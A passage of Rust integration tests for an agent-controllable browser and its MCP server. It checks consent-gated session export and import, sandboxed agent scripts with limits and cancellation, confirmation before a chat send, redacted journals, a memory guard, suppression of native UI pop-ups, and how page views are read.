    let imported = c.ok(
        "session.import",
        json!({"blob": exported["blob"], "key": exported["key"]}),
    );
    assert_eq!(imported["cookies"], 2, "{imported}");
    assert_eq!(imported["partial"], 0, "{imported}");
    assert_eq!(imported["records"], exported["records"], "{imported}");
    let after = read_stores(&mut c, &base);
    for k in ["js_cookie", "http_only", "local", "idb", "idb_types"] {
        assert_eq!(after[k], true, "{k} in C after import: {after}");
    }
    // Cache Storage and service workers don't travel (the site rebuilds them).
    assert_eq!(after["cache"], false);
    // They stay: kill -9 of C's host and a cold start.
    let pid: i32 = std::fs::read_to_string(d.session_dir(&c_id).join("host.pid"))
        .unwrap()
        .trim()
        .parse()
        .unwrap();
    unsafe { libc::kill(pid, libc::SIGKILL) };
    drop(c);
    std::thread::sleep(Duration::from_millis(500));
    let mut c = d.attach(&c_id, "mover");
    let later = read_stores(&mut c, &base);
    assert_eq!(later["http_only"], true, "after a cold start: {later}");
    assert_eq!(later["js_cookie"], true, "after a cold start: {later}");
    drop(c);
    drop(d);

    // In the user's browser, the user decides.
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let path = app.profile().to_path_buf();
    let ask = std::thread::spawn(move || {
        let mut g = Agent::connect(&path);
        g.ok("hello", json!({"protocol": "0.1", "token": "mover"}));
        g.call("session.export", json!({"timeout_ms": 30_000}))
    });
    app.until("export request", |s| {
        s["windows"][0]["agent_bar"]
            .as_str()
            .is_some_and(|t| t.contains("asks for a copy of this browser's site data"))
    });
    app.call(Command::Click {
        control: "agent_bar_secondary".into(),
    });
    assert_eq!(ask.join().unwrap(), Err("forbidden".into()));
    app.quit();
}

/// IT-236: scripts. A program drives the agent's pages from the sandboxed worker and returns a result;
/// its actions are journaled under its id; an error stops it with the line and the page as it was; limits on
/// actions and time hold; connection-bound methods are refused; another connection can cancel it.
#[test]
#[ignore]
fn it236_scripts() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "scripter"}));
    let base = fx.url("");
    let ok = a.ok(
        "script.run",
        json!({"args": {"base": base}, "source": r#"
            const p = await browser.open(args.base + '/keys');
            const q = await p.find('textbox', 'Query');
            await p.type(q, 'from a script');
            await p.press('Enter');
            await p.waitFor('submitted from a script');
            log('typed into', q.name);
            result({ text: await p.read(), page: p.id });
        "#}),
    );
    assert!(
        ok["result"]["text"]
            .as_str()
            .unwrap()
            .contains("submitted from a script"),
        "{ok}"
    );
    assert_eq!(ok["logs"], json!(["typed into Query"]));
    assert_eq!(
        (ok["actions"].as_u64(), ok["navigations"].as_u64()),
        (Some(2), Some(1))
    );
    let journal = a.ok("journal.query", json!({"kind": "action."}))["entries"].clone();
    let by_script = journal
        .as_array()
        .unwrap()
        .iter()
        .filter(|e| e["data"]["script"] == ok["script"])
        .count();
    assert_eq!(by_script, 3, "open, type, press: {journal}");

    // An error: its line, and the page as the script left it.
    let err = a.call(
        "script.run",
        json!({"args": {"base": base}, "source": "const p = await browser.open(args.base + '/keys');\nawait p.click(await p.find('button', 'Nope'));"}),
    );
    assert_eq!(err, Err("script_failed".into()));
    let data = &a.last_error["data"];
    assert_eq!(data["line"], 2, "{data}");
    assert!(a.last_error["message"].as_str().unwrap().contains("Nope"));
    assert!(
        data["tree"]["nodes"]
            .as_array()
            .is_some_and(|n| !n.is_empty()),
        "{data}"
    );

    // Limits: actions, time.
    let limited = a.call(
        "script.run",
        json!({"args": {"base": base}, "max_actions": 1, "source": "const p = await browser.open(args.base + '/keys');\nawait p.press('Tab');\nawait p.press('Tab');"}),
    );
    assert_eq!(limited, Err("script_failed".into()));
    assert!(
        a.last_error["message"]
            .as_str()
            .unwrap()
            .contains("more than 1 actions"),
        "{}",
        a.last_error
    );
    let t = Instant::now();
    assert_eq!(
        a.call(
            "script.run",
            json!({"timeout_ms": 500, "source": "for (;;) {}"})
        ),
        Err("script_failed".into())
    );
    assert!(
        a.last_error["message"]
            .as_str()
            .unwrap()
            .contains("ran out of time")
    );
    assert!(t.elapsed() < Duration::from_secs(4));
    // Connection-bound and session methods aren't for scripts.
    let refused = a.ok(
        "script.run",
        json!({"source": "try { await browser.call('session.list') } catch (e) { result(e.kind) }"}),
    );
    assert_eq!(refused["result"], "forbidden");

    // Cancelled from another connection.
    let path = app.profile().to_path_buf();
    let long = std::thread::spawn(move || {
        let mut b = Agent::connect(&path);
        b.ok("hello", json!({"protocol": "0.1", "token": "scripter"}));
        let r = b.call(
            "script.run",
            json!({"timeout_ms": 30_000, "args": {"base": base}, "source": "const p = await browser.open(args.base + '/keys');\nawait p.waitFor('never there', {timeout_ms: 25000});"}),
        );
        (r, b.last_error.clone())
    });
    let script = loop {
        let j = a.ok("journal.query", json!({"kind": "action."}))["entries"].clone();
        let ids: Vec<Value> = j
            .as_array()
            .unwrap()
            .iter()
            .map(|e| e["data"]["script"].clone())
            .filter(|s| !s.is_null())
            .collect();
        if let Some(s) = ids.last().filter(|s| **s != ok["script"])
            && a.call("script.cancel", json!({"script": s})).is_ok()
        {
            break s.clone();
        }
        std::thread::sleep(Duration::from_millis(100));
    };
    let (r, e) = long.join().unwrap();
    assert_eq!(r, Err("script_failed".into()));
    assert!(e["message"].as_str().unwrap().contains("cancelled"), "{e}");
    assert!(
        a.call("script.cancel", json!({"script": script})).is_err(),
        "already gone"
    );
    // A script's worker never outlives the browser: with a long script running, the browser is ended at once
    // (`kill -9`); its worker goes too, though the script had most of a minute left. Before that, a worker ends on
    // SIGTERM like any process (the browser itself has that signal ignored, to take it its own way).
    let workers = |of: u32| -> Vec<u32> {
        let out = std::process::Command::new("pgrep")
            .args(["-P", &of.to_string(), "-f", "purowser-script"])
            .output()
            .unwrap();
        String::from_utf8_lossy(&out.stdout)
            .lines()
            .filter_map(|l| l.trim().parse().ok())
            .collect()
    };
    let alive = |pid: u32| unsafe { libc::kill(pid as i32, 0) } == 0;
    let gone_within = |pid: u32, secs: u64| {
        let end = Instant::now() + Duration::from_secs(secs);
        while alive(pid) && Instant::now() < end {
            std::thread::sleep(Duration::from_millis(50));
        }
        !alive(pid)
    };
    // Busy by itself (its own waits), not waiting for an answer of the browser's: an answer that never comes ends
    // a script anyway.
    let run_long = |path: std::path::PathBuf| {
        std::thread::spawn(move || {
            let mut b = Agent::connect(&path);
            b.ok("hello", json!({"protocol": "0.1", "token": "scripter"}));
            let _ = b.call(
                "script.run",
                json!({"timeout_ms": 50_000, "source": "for (let i = 0; i < 9; i++) await sleep(5000);"}),
            );
        })
    };
    let pid = app.pid();
    let first = run_long(app.profile().to_path_buf());
    let worker = loop {
        if let Some(w) = workers(pid).first() {
            break *w;
        }
        std::thread::sleep(Duration::from_millis(50));
    };
    unsafe { libc::kill(worker as i32, libc::SIGTERM) };
    assert!(gone_within(worker, 3), "the worker ignored SIGTERM");
    let _ = first.join();
    let _second = run_long(app.profile().to_path_buf());
    let worker = loop {
        if let Some(w) = workers(pid).first() {
            break *w;
        }
        std::thread::sleep(Duration::from_millis(50));
    };
    drop(a);
    let _profile = app.kill_keep_profile();
    assert!(
        gone_within(worker, 3),
        "the script's worker outlived the browser"
    );
}

/// IT-290: a chat app whose conversation is in a shadow root, loading behind a progress bar (the steps of a real
/// task that sent a photo in a chat). Over MCP: the empty shell is waited out, so the first answer has the message
/// box; text waits and `read` see the shadow root; a selector that matches nothing answers with the refs to use;
/// the button over a hidden file input is marked `upload here` and takes files; a paste says whether the page shows
/// the image; the send is held for a look (journaled) and, confirmed, answers with what came up in the log; the
/// journal names the button that was clicked, though it was gone after.
#[test]
#[ignore]
fn it290_attach_and_send_in_a_shadow_root_chat() {
    use serde_json::json;
    use std::io::{BufRead, BufReader, Write};
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let socket = pw_mcp::client::socket_from_profile(app.profile()).unwrap();
    let (in_rx, mut in_tx) = std::io::pipe().unwrap();
    let (out_rx, out_tx) = std::io::pipe().unwrap();
    std::thread::spawn(move || {
        let client = pw_mcp::client::Client::new(socket, "it290");
        pw_mcp::server::serve(BufReader::new(in_rx), out_tx, client).unwrap();
    });
    let mut out = BufReader::new(out_rx);
    let mut id = 0;
    let mut call = |name: &str, arguments: Value| -> (bool, String) {
        id += 1;
        let msg = json!({"jsonrpc": "2.0", "id": id, "method": "tools/call",
            "params": {"name": name, "arguments": arguments}});
        writeln!(in_tx, "{msg}").unwrap();
        loop {
            let mut line = String::new();
            out.read_line(&mut line).unwrap();
            let v: Value = serde_json::from_str(&line).unwrap();
            if v["id"] == id {
                let r = &v["result"];
                return (
                    r["isError"] == true,
                    r["content"][0]["text"]
                        .as_str()
                        .unwrap_or_default()
                        .to_string(),
                );
            }
        }
    };
    let ref_of = |text: &str, what: &str| -> u64 {
        let line = text
            .lines()
            .find(|l| l.contains(what))
            .unwrap_or_else(|| panic!("no `{what}` in:\n{text}"));
        line[line.find('[').unwrap() + 1..line.find(']').unwrap()]
            .parse()
            .unwrap()
    };
    // The shell shows a moving progress bar for 7 s: past the 5 s a guess gets, the load is waited out.
    let started = Instant::now();
    let (err, opened) = call(
        "open_page",
        json!({"url": fx.url("/app-chat?load_ms=7000")}),
    );
    assert!(!err, "{opened}");
    assert!(started.elapsed() >= Duration::from_secs(7), "{opened}");
    assert!(!opened.contains("not ready"), "{opened}");
    let page = opened.split_whitespace().nth(1).unwrap().to_string();
    let message = ref_of(&opened, "textbox \"Message\"");
    let attach = ref_of(&opened, "button \"Add attachment\" (upload here)");
    // A plain click on it opens a file chooser: cancelled and said, with the tool that takes the files (the upload
    // further down still works: nothing is left held).
    let (err, clicked) = call("click", json!({"page": page, "ref": attach}));
    assert!(!err, "{clicked}");
    assert!(
        clicked.contains(&format!(
            "it opened a file chooser (cancelled): give the files with upload on the same element [{attach}]"
        )),
        "{clicked}"
    );
    // Text inside the shadow root: waits and plain-text reads see it.
    let (err, waited) = call(
        "wait_for",
        json!({"page": page, "text": "Robin Vale", "timeout_s": 3}),
    );
    assert!(!err, "{waited}");
    let (_, text) = call("read", json!({"page": page, "format": "text"}));
    assert!(text.contains("See you soon"), "{text}");
    // A script that opens the chat again with `reuse` gets the tab back (no second copy), and its wait sees the
    // shadow root.
    let (err, ran) = call(
        "run_script",
        json!({"source": format!(
            "const p = await browser.open({}, {{reuse: true}});\n\
             await browser.call('wait.text', {{page: p.id, text: 'Robin Vale', timeout_ms: 3000}});\n\
             result(p.id);",
            serde_json::to_string(&fx.url("/app-chat?load_ms=7000")).unwrap()
        )}),
    );
    assert!(!err, "{ran}");
    assert!(ran.contains(&format!("result: \"{page}\"")), "{ran}");
    // A script that takes itself for page code is told what to use; a find that misses names what is there.
    let (err, in_page) = call("run_script", json!({"source": "result(document.title);"}));
    assert!(
        err && in_page.contains("scripts run beside your pages"),
        "{in_page}"
    );
    let (err, missed_find) = call(
        "run_script",
        json!({"source": format!(
            "const p = await browser.open({}, {{reuse: true}});\nawait p.find('textbox', 'Start a new message');",
            serde_json::to_string(&fx.url("/app-chat?load_ms=7000")).unwrap()
        )}),
    );
    assert!(
        err && missed_find.contains("textbox names here: \"Message\""),
        "{missed_find}"
    );
    let (err, no_what) = call("wait_for", json!({"page": page}));
    assert!(err && no_what.contains("already waited for"), "{no_what}");
    // Many new elements at once: the first of them, and how many more, not a bare "clicked".
    let contacts = ref_of(&opened, "button \"Show contacts\"");
    let (_, shown) = call("click", json!({"page": page, "ref": contacts}));
    assert!(
        shown.contains("new or changed on the page:")
            && shown.contains("… and 3 more: view shows them"),
        "{shown}"
    );
    // It said to look: the look is the new baseline for what later actions report.
    let (err, looked) = call("view", json!({"page": page}));
    assert!(!err && looked.contains("Contact 14"), "{looked}");
    // Paste an image into the message box: the answer says the page shows it, and that Send came up.
    let (err, copied) = call(
        "copy_image",
        json!({"page": page, "url": fx.url("/net/pic.svg")}),
    );
    assert!(!err, "{copied}");
    let path = copied.rsplit("kept at ").next().unwrap().trim().to_string();
    // A guessed selector (once there is something to paste): the answer names the refs to use instead.
    let (err, missed) = call(
        "paste",
        json!({"page": page, "selector": "[data-testid=\"composer\"]"}),
    );
    assert!(err, "{missed}");
    assert!(
        missed.contains("Use a ref instead")
            && missed.contains(&format!("[{message}] textbox \"Message\""))
            && missed.contains(&format!("[{attach}] button \"Add attachment\"")),
        "{missed}"
    );
    let (err, pasted) = call("paste", json!({"page": page, "ref": message}));
    assert!(!err, "{pasted}");
    assert!(
        pasted.contains("the page shows a new image: “pic.svg”"),
        "{pasted}"
    );
    assert!(pasted.contains("button \"Send\""), "{pasted}");
    let send = ref_of(&pasted, "button \"Send\"");
    let (err, typed) = call(
        "type",
        json!({"page": page, "ref": message, "text": "for you"}),
    );
    assert!(!err, "{typed}");
    // The send is held for a look first: the message box's text (no form around it) and what the page showed of
    // the attachment.
    let (_, held) = call("click", json!({"page": page, "ref": send}));
    assert!(held.starts_with("not done yet"), "{held}");
    assert!(
        held.contains(&format!(
            "[{message}] textbox \"Message\" value=\"for you\""
        )),
        "{held}"
    );
    assert!(held.contains("the page showed it as: “pic.svg”"), "{held}");
    let (err, sent) = call("click", json!({"page": page, "ref": send, "confirm": true}));
    assert!(!err, "{sent}");
    assert!(
        sent.contains("the page shows a new image: “pic.svg”")
            && sent.contains("in log “Messages”"),
        "{sent}"
    );
    assert!(
        sent.contains("new in log “Messages”: for you · Sent"),
        "{sent}"
    );
    // A text-only message after it: its preview names no attachment (the photo went with the last send).
    let (_, typed) = call(
        "type",
        json!({"page": page, "ref": message, "text": "words only"}),
    );
    let send = ref_of(&typed, "button \"Send\"");
    let (_, held) = call("click", json!({"page": page, "ref": send}));
    assert!(held.starts_with("not done yet"), "{held}");
    assert!(!held.contains("attached by you"), "{held}");
    // The avatar inside the shadow root: `extract` lists it, `copy_image` takes it by selector.
    let (_, images) = call("extract", json!({"page": page, "kinds": ["images"]}));
    assert!(
        images.contains("pic.svg") && images.contains("avatar"),
        "{images}"
    );
    let (err, again) = call(
        "copy_image",
        json!({"page": page, "selector": "header img"}),
    );
    assert!(!err, "{again}");
    // The button over the hidden file input takes the file.
    let (err, uploaded) = call(
        "upload",
        json!({"page": page, "ref": attach, "files": [path]}),
    );
    assert!(!err, "{uploaded}");
    assert!(
        uploaded.contains("the page shows a new image: “pic.svg”")
            && uploaded.contains("the file input holds pic.svg"),
        "{uploaded}"
    );
    // Another view at another address within the page: its old picture and line aren't reported as new.
    let older = ref_of(&opened, "button \"Older messages\"");
    let (_, moved) = call("click", json!({"page": page, "ref": older}));
    assert!(moved.contains("navigated to"), "{moved}");
    assert!(
        !moved.contains("new image") && !moved.contains("new in log"),
        "{moved}"
    );
    // A frame whose message log stays empty while its data comes (4 s): the load waits for the messages.
    let started = Instant::now();
    let (err, late) = call(
        "open_page",
        json!({"url": fx.url("/app-chat?data_ms=4000"), "then": "read"}),
    );
    assert!(!err, "{late}");
    assert!(started.elapsed() >= Duration::from_secs(4), "{late}");
    assert!(late.contains("See you soon"), "{late}");
    // A plain file input that shows no preview: the answer says what it holds, not that the page may not have
    // taken it.
    let (_, form) = call("open_page", json!({"url": fx.url("/upload")}));
    let form_page = form.split_whitespace().nth(1).unwrap().to_string();
    let input = ref_of(&form, "[");
    let (err, plain) = call(
        "upload",
        json!({"page": form_page, "ref": input, "files": [path]}),
    );
    assert!(!err, "{plain}");
    assert!(
        plain.contains("the file input holds pic.svg") && !plain.contains("may not have taken"),
        "{plain}"
    );
    // The journal: the hold and the confirm, and the Send button named, though it was replaced after.
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "it290"}));
    let j = a.ok("journal.query", json!({"limit": 200}));
    let entries = j["entries"].as_array().unwrap();
    let note = |label: &str| {
        entries
            .iter()
            .any(|e| e["kind"] == "agent.note" && e["data"]["label"] == label)
    };
    assert!(note("held") && note("confirmed"), "{j}");
    assert!(
        entries.iter().any(|e| e["kind"] == "action.done"
            && e["data"]["method"] == "act.click"
            && e["data"]["target_desc"]["name"] == "Send"
            && e["data"]["effects"]["said"][0] == "log “Messages”: [redacted 2 lines]"),
        "{j}"
    );
    // What the page said is kept as counts, not its words: a chat's lines are other people's messages too.
    assert!(!j.to_string().contains("for you"), "{j}");
    app.quit();
}

/// IT-291: a page the memory guard stops answers an agent's next call with why (the MB it reached, load it again)
/// instead of WebKit's error for a page with no process; loading it again clears that. A tab its agent is working
/// on gets the in-use room before it is stopped.
#[test]
#[ignore]
fn it291_a_page_stopped_for_memory_says_so() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_GUARD_MB", "300")],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "it291"}));
    let p = a.ok("page.open", json!({"url": fx.url("/memgrow")}))["page"].clone();
    // About 160 MB a second against 300: the guard (every second) stops it within a few seconds.
    let start = Instant::now();
    let err = loop {
        match a.call("tree.view", json!({"page": p})) {
            Err(e) if e == "engine_crashed" => break a.last_error.clone(),
            _ if start.elapsed() > Duration::from_secs(30) => panic!("not stopped within 30 s"),
            _ => std::thread::sleep(Duration::from_millis(300)),
        }
    };
    assert!(
        err["message"]
            .as_str()
            .is_some_and(|m| m.contains("over the memory limit") && m.contains("Load it again")),
        "{err}"
    );
    assert_eq!(err["data"]["reason"], "memory_limit", "{err}");
    // The agent was working on it (a call every 300 ms): it had the in-use room (40% against 25%: 480 MB here),
    // not the 300 MB of a tab left alone.
    let mb: u64 = err["message"]
        .as_str()
        .and_then(|m| m.split("it used ").nth(1))
        .and_then(|m| m.split(' ').next())
        .and_then(|n| n.parse().ok())
        .unwrap_or(0);
    assert!(mb > 450, "stopped at {mb} MB: {err}");
    // Loaded again: answers as usual (and is stopped again later; this test only needs the first answer).
    a.ok(
        "page.navigate",
        json!({"page": p, "url": fx.url("/page?title=Calm")}),
    );
    let tree = a.ok("tree.view", json!({"page": p}));
    assert!(tree.to_string().contains("next"), "{tree}");
    app.quit();
}

/// IT-292: a list in columns cut by a view's budget (on-screen first: the second column's top over the first
/// column's lower items) is marked where the hole is, so the list isn't read as whole.
#[test]
#[ignore]
fn it292_a_hole_in_a_cut_view_is_marked() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "it292"}));
    let p = a.ok("page.open", json!({"url": fx.url("/columns")}))["page"].clone();
    let t = a.ok("tree.view", json!({"page": p, "budget_bytes": 2500}));
    assert_eq!(t["truncated"], true, "{t}");
    let names: Vec<String> = t["nodes"]
        .as_array()
        .unwrap()
        .iter()
        .map(|n| n["name"].as_str().unwrap_or_default().to_string())
        .collect();
    // Book 9 (the second column's first) is kept while Book 8 (the first column's last, below the screen) isn't.
    assert!(
        names.contains(&"Book 9".to_string()) && !names.contains(&"Book 8".to_string()),
        "{names:?}"
    );
    let gaps = t["gaps"].as_array().cloned().unwrap_or_default();
    let nine = t["nodes"]
        .as_array()
        .unwrap()
        .iter()
        .find(|n| n["name"] == "Book 9")
        .unwrap()["ref"]
        .clone();
    assert!(
        gaps.iter()
            .any(|g| g["before"] == nine && g["left_out"].as_u64().unwrap_or(0) > 0),
        "no hole marked before Book 9: {gaps:?} {names:?}"
    );
    app.quit();
}

/// IT-293: a huge page (20,000 rows of links in a table without headers) through the MCP server: the default view,
/// a find that reaches a row near the end, and a click on that row (its send check looks at the whole page) each
/// answer within a few seconds. A header search per row once made such a page take longer than a call may.
#[test]
#[ignore]
fn it293_a_huge_page_answers_in_time() {
    use serde_json::json;
    use std::io::{BufRead, BufReader, Write};
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let socket = pw_mcp::client::socket_from_profile(app.profile()).unwrap();
    let (in_rx, mut in_tx) = std::io::pipe().unwrap();
    let (out_rx, out_tx) = std::io::pipe().unwrap();
    let server = std::thread::spawn(move || {
        let client = pw_mcp::client::Client::new(socket, "it293");
        pw_mcp::server::serve(BufReader::new(in_rx), out_tx, client).unwrap();
    });
    let mut out = BufReader::new(out_rx);
    let mut id = 0;
    let mut tool = |name: &str, arguments: Value| -> (Duration, String) {
        id += 1;
        let t0 = Instant::now();
        writeln!(
            in_tx,
            "{}",
            json!({"jsonrpc": "2.0", "id": id, "method": "tools/call",
                   "params": {"name": name, "arguments": arguments}})
        )
        .unwrap();
        let mut line = String::new();
        out.read_line(&mut line).unwrap();
        let v: Value = serde_json::from_str(&line).unwrap();
        let text = v["result"]["content"][0]["text"]
            .as_str()
            .unwrap_or_default()
            .to_string();
        assert_eq!(v["result"]["isError"], false, "{name}: {text}");
        (t0.elapsed(), text)
    };
    let (_, opened) = tool("open_page", json!({"url": fx.url("/huge"), "then": "none"}));
    let page = opened.split_whitespace().nth(1).unwrap().to_string();
    let (view_t, view) = tool("view", json!({"page": page}));
    assert!(view.contains("pkg-00000"), "{view}");
    let (find_t, found) = tool("view", json!({"page": page, "find": "zeta-cli"}));
    let line = found
        .lines()
        .find(|l| l.contains("\"zeta-cli\""))
        .expect(&found);
    let r: u32 = line[1..line.find(']').unwrap()].parse().unwrap();
    // `then` with words: the new page's parts with them, in the click's answer.
    let (click_t, clicked) = tool(
        "click",
        json!({"page": page, "ref": r, "then": "read zeta-cli"}),
    );
    assert!(
        clicked.contains("navigated to") && clicked.contains("zeta-cli"),
        "{clicked}"
    );
    eprintln!("IT-293 view {view_t:?}, find {find_t:?}, click {click_t:?}");
    for (what, t) in [("view", view_t), ("find", find_t), ("click", click_t)] {
        assert!(t < Duration::from_secs(8), "{what} took {t:?}");
    }
    drop(in_tx);
    server.join().unwrap();
    app.quit();
}

/// IT-294: with `PUROWSER_LANG` (tests and benchmarks), pages are asked for in that language, whatever the system's.
#[test]
#[ignore]
fn it294_pages_are_asked_for_in_the_set_language() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_LANG", "en-US")],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "it294"}));
    let p = a.ok("page.open", json!({"url": fx.url("/lang")}))["page"].clone();
    let said = a.ok("tree.read", json!({"page": p})).to_string();
    // That language first (WebKit adds its base, `en`), and none of the system's.
    assert!(said.contains("\"text\":\"en-US"), "{said}");
    let langs = said.split("\"text\":\"").nth(1).unwrap_or_default();
    assert!(
        langs.split(',').all(|l| l.trim_start().starts_with("en")),
        "{said}"
    );
    app.quit();
}

/// IT-295: an agent's page never puts the browser's own UI on the user's screen. A click on a drop-down list or a
/// color field is refused with what to use instead (the list's options named); what a page opens from an agent's
/// click or keys (a list's menu, a date picker, a list's suggestions, a color picker) is closed as it opens and told
/// in `effects.blocked_ui`. After every action the app shows the same windows as before it.
#[test]
#[ignore]
fn it295_agent_pages_keep_native_ui_off_the_screen() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "it295"}));
    let p = a.ok("page.open", json!({"url": fx.url("/native-ui")}))["page"].clone();
    let sel = |css: &str| json!({"selector": css});
    // The window on screen first (the baseline: the user's window).
    let start = Instant::now();
    let mut before = app.call(Command::VisibleWindows);
    while before.as_array().is_none_or(Vec::is_empty) && start.elapsed() < Duration::from_secs(5) {
        std::thread::sleep(Duration::from_millis(100));
        before = app.call(Command::VisibleWindows);
    }

    // Refused before anything opens, with what to do instead.
    assert!(
        a.call("act.click", json!({"page": p, "target": sel("#size")}))
            .is_err()
    );
    let why = a.last_error.to_string();
    assert!(
        why.contains("not_actionable") || why.contains("-32006"),
        "{why}"
    );
    assert!(
        why.contains("Use select") && why.contains("Small") && why.contains("Large"),
        "{why}"
    );
    assert!(
        a.call("act.click", json!({"page": p, "target": sel("#shade")}))
            .is_err()
    );
    assert!(
        a.last_error.to_string().contains("fill"),
        "{}",
        a.last_error
    );
    a.ok(
        "act.select",
        json!({"page": p, "target": sel("#size"), "label": "Large"}),
    );
    assert_eq!(app.call(Command::VisibleWindows), before);

    // What the page opens from the agent's input is closed and said.
    let mut blocked = Vec::new();
    for (method, params) in [
        ("act.click", json!({"page": p, "target": sel("#day")})),
        (
            "act.type",
            json!({"page": p, "target": sel("#fruit"), "text": "Ap"}),
        ),
        ("act.click", json!({"page": p, "target": sel("#open-list")})),
        ("act.click", json!({"page": p, "target": sel("#pick-day")})),
        (
            "act.click",
            json!({"page": p, "target": sel("#pick-shade")}),
        ),
        ("act.press", json!({"page": p, "key": "Escape"})),
    ] {
        let r = a.ok(method, params.clone());
        std::thread::sleep(Duration::from_millis(300));
        assert_eq!(
            app.call(Command::VisibleWindows),
            before,
            "{method} {params}: {r}"
        );
        if let Some(b) = r["effects"]["blocked_ui"].as_array() {
            blocked.extend(b.iter().map(|v| format!("{method}: {v}")));
        }
    }
    // Keys that open a focused list's menu are refused the same way.
    a.ok("act.focus", json!({"page": p, "target": sel("#size")}));
    for key in ["ArrowDown", "Space"] {
        assert!(a.call("act.press", json!({"page": p, "key": key})).is_err());
        assert!(
            a.last_error.to_string().contains("Use select"),
            "{}",
            a.last_error
        );
    }
    assert_eq!(app.call(Command::VisibleWindows), before);
    eprintln!("blocked: {blocked:?}");
    assert!(!blocked.is_empty(), "nothing the page opened was seen");
    app.quit();
}

/// IT-296: a link without an address that the page makes a control (a script's click, the hand cursor: a site's
/// "Sort by" menu) is in the view and can be clicked; one that is only a named spot in the page is not listed.
#[test]
#[ignore]
fn it296_script_links_are_controls() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "it296"}));
    let p = a.ok("page.open", json!({"url": fx.url("/native-ui")}))["page"].clone();
    let tree = a.ok("tree.view", json!({"page": p}));
    let sort = tree["nodes"]
        .as_array()
        .unwrap()
        .iter()
        .find(|n| {
            n["role"] == "link"
                && n["name"]
                    .as_str()
                    .is_some_and(|t| t.starts_with("Most votes"))
        })
        .unwrap_or_else(|| panic!("no sort control: {tree}"))
        .clone();
    assert!(
        !tree.to_string().contains("Top of the list"),
        "a named spot listed: {tree}"
    );
    a.ok(
        "act.click",
        json!({"page": p, "target": {"ref": sort["ref"]}}),
    );
    a.ok(
        "wait.text",
        json!({"page": p, "text": "sorted by votes", "timeout_ms": 5000}),
    );
    app.quit();
}

/// IT-297: a drop-down list says its choices in the view (the first 8 and how many), `find` finds it by one of them,
/// and `select` with a label that isn't there names the ones that are.
#[test]
#[ignore]
fn it297_lists_show_their_options() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "it297"}));
    let p = a.ok("page.open", json!({"url": fx.url("/native-ui")}))["page"].clone();
    let tree = a.ok("tree.view", json!({"page": p}));
    let size = node(&tree, "combobox", "Size").clone();
    assert_eq!(size["options"], json!(["Small", "Large"]), "{size}");
    assert!(size.get("option_count").is_none(), "{size}");
    let found = a.ok("tree.view", json!({"page": p, "find": "large"}));
    assert_eq!(node(&found, "combobox", "Size")["ref"], size["ref"]);
    assert!(
        a.call(
            "act.select",
            json!({"page": p, "target": {"ref": size["ref"]}, "label": "Huge"})
        )
        .is_err()
    );
    let why = a.last_error.to_string();
    assert!(
        why.contains("the options are") && why.contains("Small") && why.contains("Large"),
        "{why}"
    );
    a.ok(
        "act.select",
        json!({"page": p, "target": {"ref": size["ref"]}, "label": "Large"}),
    );
    app.quit();
}

/// IT-298: a page that is whole as it loads is handed over at once, but its script may still add a part (a table it
/// fetches after the load): a read or a view right after `page.open` waits until the page is quiet (data requests,
/// DOM), so it sees that part. A page that never stops changing is read after at most 1.5 s and says so
/// (`still_changing`); `now` reads at once; an older or quiet page is read at once anyway.
#[test]
#[ignore]
fn it298_a_look_right_after_open_sees_late_parts() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "it298"}));
    for _ in 0..3 {
        let p = a.ok("page.open", json!({"url": fx.url("/late-part")}))["page"].clone();
        let read = a.ok("tree.read", json!({"page": p, "format": "text"}));
        assert!(
            read["text"]
                .as_str()
                .unwrap()
                .contains("Browser compatibility"),
            "the late part is missing: {read}"
        );
        assert!(read.get("still_changing").is_none(), "{read}");
        // Once quiet, a read is quick.
        let t = Instant::now();
        a.ok("tree.read", json!({"page": p, "format": "text"}));
        assert!(
            t.elapsed() < Duration::from_millis(300),
            "{:?}",
            t.elapsed()
        );
        a.ok("page.close", json!({"page": p}));
    }
    // A page whose frame (a long footer) arrives first and its list after a quiet gap: not ready on the footer.
    let p = a.ok("page.open", json!({"url": fx.url("/footer-shell")}))["page"].clone();
    let read = a.ok("tree.read", json!({"page": p, "format": "text"}));
    assert!(
        read["text"]
            .as_str()
            .unwrap()
            .contains("Clipboard Indicator"),
        "the list is missing: {read}"
    );
    a.ok("page.close", json!({"page": p}));
